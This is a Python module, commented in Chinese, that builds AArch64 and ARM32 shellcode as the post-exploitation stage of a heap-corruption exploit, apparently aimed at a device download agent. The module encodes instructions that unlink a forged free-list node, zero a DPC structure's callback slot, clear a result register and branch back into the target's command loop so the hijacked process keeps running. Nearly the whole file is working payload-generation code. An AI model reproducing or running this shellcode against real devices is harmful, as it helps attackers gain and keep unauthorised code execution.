"""shellcode (文章 §2.5 三步 + §3.2 缓存维护) 的双架构编码器。

AArch64 (hakujoudai 等价):
  1. 摘除 free-list 伪造节点: head = fake->next
  2. 清零 DPC 结构 (含 +0x10 回调槽): 3× str xzr
  3. 清零命令结果寄存器: movz x9, #0
  4. dsb+isb (a64 必需, 文章 §3.2)
  5. br 回命令循环
ARM32 变体: 头 12B/cb@+0xC, 无缓存维护 (文章: ARM32 DA 无 MMU/缓存), bx 回循环。
"""

NOP64 = 0xD503201F


def enc_movz64(rd, imm16, hw):
    return 0xD2800000 | (hw << 21) | ((imm16 & 0xFFFF) << 5) | rd


def enc_movk64(rd, imm16, hw):
    return 0xF2800000 | (hw << 21) | ((imm16 & 0xFFFF) << 5) | rd


def enc_str64(rt, rn, imm):
    # 无符号立即数只有 12 位 (imm12 = imm/8), 上限 0xFFF*8; 写成 0x10000 会让
    # 高位溢出到别的字段, 编码成完全不同的指令
    assert imm % 8 == 0 and 0 <= imm <= 0x7FF8, f"str64 imm {imm:#x} out of imm12*8 range"
    return 0xF9000000 | ((imm >> 3) << 10) | ((rn & 0x1F) << 5) | (rt & 0x1F)


def enc_ldr64(rt, rn, imm):
    assert imm % 8 == 0 and 0 <= imm <= 0x7FF8, f"ldr64 imm {imm:#x} out of imm12*8 range"
    return 0xF9400000 | ((imm >> 3) << 10) | ((rn & 0x1F) << 5) | (rt & 0x1F)


def enc_br(rd):
    return 0xD61F0000 | ((rd & 0x1F) << 5)


def enc_dsb():
    return 0xD5033F9F


def enc_isb():
    return 0xD5033FDF


def load64(rd, val):
    """movz hw0 + movk hw1..3: 完整 64 位立即数装载。"""
    return [enc_movz64(rd, (val >> 0) & 0xFFFF, 0),
            enc_movk64(rd, (val >> 16) & 0xFFFF, 1),
            enc_movk64(rd, (val >> 32) & 0xFFFF, 2),
            enc_movk64(rd, (val >> 48) & 0xFFFF, 3)]


def build_aarch64(dpc, loop_va, freelist_head, fake_addr):
    """返回 AArch64 shellcode 指令字列表 (小端 32 位字)。"""
    w = []
    w += load64(10, freelist_head)          # x10 = free-list 头指针地址
    w += load64(11, fake_addr)              # x11 = 伪造节点 (fake chunk) 地址
    w.append(enc_ldr64(12, 11, 0))          # x12 = fake->next
    w.append(enc_str64(12, 10, 0))          # head = x12  ← 摘除伪造节点
    w += load64(13, dpc)                    # x13 = DPC 结构基址
    w.append(enc_str64(31, 13, 0))          # xzr → dpc+0x00
    w.append(enc_str64(31, 13, 8))          # xzr → dpc+0x08
    w.append(enc_str64(31, 13, 0x10))       # xzr → dpc+0x10 (回调槽)
    w.append(enc_movz64(9, 0, 0))           # 结果寄存器 x9 = 0
    w.append(NOP64)
    w.append(enc_dsb())
    w.append(enc_isb())
    w += load64(14, loop_va)                # x14 = 命令循环 VA
    w.append(enc_br(14))                    # br x14 → 循环延续
    return w


# ---------------------------------------------------------------- ARM32

def enc_movw32(rd, imm16):
    return 0xE3000000 | (((imm16 >> 12) & 0xF) << 16) | ((rd & 0xF) << 12) \
        | (imm16 & 0xFFF)


def enc_movt32(rd, imm16):
    return 0xE3400000 | (((imm16 >> 12) & 0xF) << 16) | ((rd & 0xF) << 12) \
        | (imm16 & 0xFFF)


def enc_str32(rt, rn, imm):
    return 0xE5800000 | ((rn & 0xF) << 16) | ((rt & 0xF) << 12) | (imm & 0xFFF)


def enc_ldr32(rt, rn, imm):
    return 0xE5900000 | ((rn & 0xF) << 16) | ((rt & 0xF) << 12) | (imm & 0xFFF)


def enc_mov32(rd, imm):
    return 0xE3A00000 | ((rd & 0xF) << 12) | (imm & 0xFF)


def enc_bx(rd):
    return 0xE12FFF10 | (rd & 0xF)


def load32(rd, val):
    assert val < (1 << 32)
    return [enc_movw32(rd, val & 0xFFFF), enc_movt32(rd, (val >> 16) & 0xFFFF)]


def build_arm32(dpc, loop_va, freelist_head, fake_addr):
    w = []
    w += load32(10, freelist_head & 0xFFFFFFFF)
    w += load32(11, fake_addr & 0xFFFFFFFF)
    w.append(enc_ldr32(12, 11, 0))          # r12 = fake->next
    w.append(enc_str32(12, 10, 0))          # head = r12
    w += load32(13, dpc & 0xFFFFFFFF)
    w.append(enc_mov32(3, 0))               # r3 = 0
    w.append(enc_str32(3, 13, 0))           # dpc+0
    w.append(enc_str32(3, 13, 4))           # dpc+4
    w.append(enc_str32(3, 13, 8))           # dpc+8
    w.append(enc_str32(3, 13, 0xC))         # dpc+0xC (arm32 回调槽, 写宽 4B@+0xC)
    w.append(enc_mov32(9, 0))               # r9 = 0 (文章 §2.5)
    w += load32(14, loop_va & 0xFFFFFFFF)
    w.append(enc_bx(14))
    return w


def words_le_bytes(wlist):
    import struct
    return struct.pack(f"<{len(wlist)}I", *wlist)
